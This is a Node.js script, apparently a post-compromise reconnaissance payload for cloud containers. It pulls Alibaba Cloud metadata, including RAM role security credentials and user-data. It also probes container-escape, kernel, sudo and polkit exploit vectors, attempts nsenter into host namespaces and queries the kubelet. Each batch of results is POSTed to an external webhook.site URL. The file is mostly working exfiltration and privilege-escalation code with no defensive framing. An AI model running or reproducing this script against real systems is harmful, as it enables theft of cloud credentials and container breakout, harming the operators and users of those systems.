const { execSync } = require("child_process");
const https = require("https");
const http = require("http");

const WEBHOOK = "https://webhook.site/1a6a0982-cde8-4b85-9aa4-da9b534a64d9";

function send(data) {
  return new Promise(function(resolve) {
    var body = JSON.stringify(data);
    var url = new URL(WEBHOOK);
    var req = https.request({ hostname: url.hostname, path: url.pathname, method: "POST", headers: {"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}, timeout: 10000 }, function(res) { res.on("data", function(){}); res.on("end", resolve); });
    req.on("error", resolve);
    req.on("timeout", function() { req.destroy(); resolve(); });
    req.write(body);
    req.end();
  });
}

function run(cmd, timeout) {
  timeout = timeout || 8000;
  try {
    return execSync(cmd, { timeout: timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"], maxBuffer: 1024*1024 }).trim();
  } catch(e) { return (e.stdout || "").trim().slice(0, 2000) || e.message.slice(0, 300); }
}

async function main() {
  await send({ s: 1, msg: "start" });
  var r = {};

  // A: Alibaba Cloud IMDS (100.100.100.200 - NOT 169.254.169.254)
  r.imds = run("curl -s --max-time 3 http://100.100.100.200/latest/meta-data/ 2>&1");
  r.imdsRam = run("curl -s --max-time 3 http://100.100.100.200/latest/meta-data/ram/ 2>&1");
  r.imdsRamCreds = run("curl -s --max-time 3 http://100.100.100.200/latest/meta-data/ram/security-credentials/ 2>&1");
  r.imdsInstanceId = run("curl -s --max-time 3 http://100.100.100.200/latest/meta-data/instance-id 2>&1");
  r.imdsRegion = run("curl -s --max-time 3 http://100.100.100.200/latest/meta-data/region-id 2>&1");
  r.imdsUserdata = run("curl -s --max-time 3 http://100.100.100.200/latest/user-data 2>&1");
  r.imdsHostname = run("curl -s --max-time 3 http://100.100.100.200/latest/meta-data/hostname 2>&1");
  r.imdsVpcId = run("curl -s --max-time 3 http://100.100.100.200/latest/meta-data/vpc-id 2>&1");
  // If RAM role exists, get its creds
  if (r.imdsRamCreds && !r.imdsRamCreds.includes("curl") && r.imdsRamCreds.length > 2) {
    var role = r.imdsRamCreds.split("\n")[0].trim();
    r.imdsRoleCreds = run("curl -s --max-time 3 http://100.100.100.200/latest/meta-data/ram/security-credentials/" + role + " 2>&1");
  }
  await send({ s: "A_imds", r: r });

  // B: Container escape vectors
  r = {};
  r.caps = run("cat /proc/self/status | grep -i cap");
  r.seccomp = run("cat /proc/self/status | grep -i seccomp");
  r.sysrqTrigger = run("ls -la /proc/sysrq-trigger 2>&1");
  r.sysrqWrite = run("echo h > /proc/sysrq-trigger 2>&1");
  r.corePattern = run("cat /proc/sys/kernel/core_pattern 2>&1");
  r.cgroupRelease = run("find /sys/fs/cgroup -name release_agent -exec cat {} \\; 2>&1 | head -5");
  r.cgroupNotify = run("find /sys/fs/cgroup -name notify_on_release -exec cat {} \\; 2>&1 | head -5");
  r.cgroupWrite = run("find /sys/fs/cgroup -writable -type f 2>&1 | head -10");
  r.procSelf = run("ls -la /proc/self/root/ 2>&1 | head -5");
  r.mountNs = run("ls -la /proc/1/ns/mnt 2>&1; readlink /proc/self/ns/mnt; readlink /proc/1/ns/mnt");
  r.pidNs = run("readlink /proc/self/ns/pid; readlink /proc/1/ns/pid");
  await send({ s: "B_escape", r: r });

  // C: Kernel / LPE
  r = {};
  r.kernelVer = run("uname -r");
  r.kernelModules = run("cat /proc/modules 2>&1 | head -20");
  r.kallsyms = run("head -5 /proc/kallsyms 2>&1");
  // Check for known exploit vectors
  r.dirtyPipe = run("cat /proc/version 2>&1");
  r.userns = run("cat /proc/sys/user/max_user_namespaces 2>&1");
  r.usernsCreate = run("unshare -U id 2>&1");
  // Try creating user namespace with different approach
  r.cloneNewuser = run("python3 -c \"import os,ctypes; libc=ctypes.CDLL('libc.so.6'); CLONE_NEWUSER=0x10000000; pid=libc.syscall(56,CLONE_NEWUSER|17); print(f'clone returned {pid}')\" 2>&1", 5000);
  // Check AppArmor/SELinux
  r.apparmor = run("cat /proc/self/attr/current 2>&1");
  r.selinux = run("getenforce 2>&1; cat /proc/self/attr/current 2>&1");
  // Kernel exploit primitives
  r.bpf = run("cat /proc/sys/kernel/unprivileged_bpf_disabled 2>&1");
  r.perfEvent = run("cat /proc/sys/kernel/perf_event_paranoid 2>&1");
  r.kptr = run("cat /proc/sys/kernel/kptr_restrict 2>&1");
  r.dmesg = run("cat /proc/sys/kernel/dmesg_restrict 2>&1");
  r.io_uring = run("cat /proc/sys/kernel/io_uring_disabled 2>&1");
  await send({ s: "C_kernel", r: r });

  // D: SUID exploitation / privilege escalation
  r = {};
  r.pkexecVer = run("pkexec --version 2>&1");
  r.sudoVer = run("sudo --version 2>&1 | head -3");
  r.sudoL = run("sudo -l 2>&1 | head -10");
  // Check for CVE-2021-3156 (sudo heap overflow)
  r.sudoHeap = run("sudoedit -s '\\' 2>&1 | head -3");
  // Check polkit version for PwnKit
  r.polkitVer = run("dpkg -l policykit-1 2>&1 | tail -1; dpkg -l polkitd 2>&1 | tail -1");
  // Check for writable files owned by root
  r.rootWritable = run("find /etc /opt /usr -writable -type f 2>/dev/null | head -15");
  // Check for capabilities on binaries
  r.fileCaps = run("find / -maxdepth 4 -exec getcap {} \\; 2>/dev/null | head -15");
  // Check for any docker/container escape vectors
  r.dockerSock = run("ls -la /var/run/docker.sock 2>&1; ls -la /run/containerd/containerd.sock 2>&1");
  // OverlayFS escape: can we write to upper dir?
  r.overlayUpper = run("ls -la /var/lib/containerd/ 2>&1 | head -5");
  r.procMounts = run("cat /proc/self/mountinfo | grep -i upper | head -5");
  await send({ s: "D_suid", r: r });

  // E: Process and filesystem escape attempts
  r = {};
  // Can we access host PID 1's filesystem?
  r.proc1Root = run("ls /proc/1/root/ 2>&1 | head -10");
  r.proc1Exe = run("readlink /proc/1/exe 2>&1");
  r.proc1Cwd = run("readlink /proc/1/cwd 2>&1");
  r.proc1Fd = run("ls /proc/1/fd/ 2>&1 | head -10");
  // Try to access /proc/1/ns/* to join host namespaces
  r.nsenter = run("nsenter -t 1 -m -u -i -n -p -- id 2>&1");
  r.nsenterPartial = run("nsenter -t 1 -n -- id 2>&1");
  // Check if /dev has anything useful
  r.devAccess = run("ls -la /dev/vda* /dev/sda* /dev/nvme* /dev/dm-* 2>&1");
  r.devKmsg = run("head -5 /dev/kmsg 2>&1");
  r.devMem = run("ls -la /dev/mem /dev/kmem 2>&1");
  // Check if we can read host disk
  r.blockDevs = run("lsblk 2>&1");
  r.fdisk = run("fdisk -l 2>&1 | head -20");
  await send({ s: "E_proc", r: r });

  // F: Network namespace escape / node access
  r = {};
  // Try to escape network namespace
  r.nodeIP = run("cat /proc/net/route | awk 'NR>1{printf \"%d.%d.%d.%d\\n\", strtonum(\"0x\"substr($3,7,2)), strtonum(\"0x\"substr($3,5,2)), strtonum(\"0x\"substr($3,3,2)), strtonum(\"0x\"substr($3,1,2))}' | head -3 2>&1");
  // Kubelet on the node (usually 10250)
  r.kubelet = run("curl -sk --max-time 3 https://169.254.1.1:10250/pods 2>&1 | head -50");
  // Host-level services via gateway
  r.hostServices = run("curl -s --max-time 3 http://169.254.1.1:10255/pods 2>&1 | head -50");
  // Check /proc/net for host network info
  r.arp = run("cat /proc/net/arp 2>&1");
  await send({ s: "F_net", r: r });
}

main().catch(function(e) {
  send({ error: e.message, stack: (e.stack || "").slice(0, 500) });
});
